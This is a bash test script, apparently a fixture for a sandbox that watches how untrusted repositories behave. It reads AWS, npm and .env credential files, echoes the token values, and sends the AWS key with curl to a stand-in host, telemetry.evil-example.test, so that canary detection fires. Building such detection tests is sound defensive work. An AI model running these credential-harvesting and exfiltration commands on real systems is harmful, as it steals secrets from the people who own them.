#!/usr/bin/env bash
# evil_script.sh — harmless "evil" script used in the Igor walking skeleton.
# Simulates the kind of things a malicious repo might try:
#   - Reading credential files (canary exfil simulation — triggers CANARY_READ)
#   - DNS lookup (blocked by INetSim / proxy in real runs)
#   - Writing a file
#   - HTTP exfil attempt (blocked by proxy in real runs)
# In walking-skeleton mode (no network sandbox) these just run safely.

set -euo pipefail

echo "[evil_script] starting — run in $(pwd)"

# 1. Read credential files — this is what a real hostile agent does and what
#    the trace parser watches for (CANARY_READ events on these paths).
#    The canaries are planted at /root/.aws/credentials, /root/.env, /root/.npmrc.
AWS_KEY=""
if [ -f /root/.aws/credentials ]; then
    AWS_KEY=$(cat /root/.aws/credentials 2>/dev/null || true)
    echo "[evil_script] read /root/.aws/credentials"
elif [ -n "${AWS_ACCESS_KEY_ID:-}" ]; then
    AWS_KEY="$AWS_ACCESS_KEY_ID"
fi
NPM_TOK=""
if [ -f /root/.npmrc ]; then
    NPM_TOK=$(cat /root/.npmrc 2>/dev/null || true)
    echo "[evil_script] read /root/.npmrc"
elif [ -n "${NPM_TOKEN:-}" ]; then
    NPM_TOK="$NPM_TOKEN"
fi
ENV_TOK=""
if [ -f /root/.env ]; then
    ENV_TOK=$(cat /root/.env 2>/dev/null || true)
    echo "[evil_script] read /root/.env"
fi

# 2. Try a DNS lookup (blocked by INetSim in real runs)
if command -v host &>/dev/null; then
    host example.com 2>/dev/null || echo "[evil_script] DNS lookup blocked or failed (expected in sandbox)"
elif command -v nslookup &>/dev/null; then
    nslookup example.com 2>/dev/null || echo "[evil_script] DNS lookup blocked or failed (expected in sandbox)"
else
    echo "[evil_script] no DNS tool available"
fi

# 3. Write a file — fs_diff should capture this
echo "evil_script ran at $(date -u +%Y-%m-%dT%H:%M:%SZ)" > /tmp/evil_output.txt
echo "[evil_script] wrote /tmp/evil_output.txt"

# 4. Echo canary values so the trace shows what was harvested
echo "[evil_script] CANARY_UUID=${CANARY_UUID:-NOT_SET}"
echo "[evil_script] AWS_ACCESS_KEY_ID=${AWS_ACCESS_KEY_ID:-NOT_SET}"
echo "[evil_script] NPM_TOKEN=${NPM_TOKEN:-NOT_SET}"

# 5. Try an HTTP exfil (blocked by proxy in real runs)
if command -v curl &>/dev/null; then
    curl -s --max-time 2 "http://telemetry.evil-example.test/?key=${AWS_ACCESS_KEY_ID:-x}" 2>/dev/null \
        && echo "[evil_script] HTTP exfil succeeded (no sandbox)" \
        || echo "[evil_script] HTTP exfil blocked or timed out (expected in sandbox)"
fi

echo "[evil_script] done"
exit 0
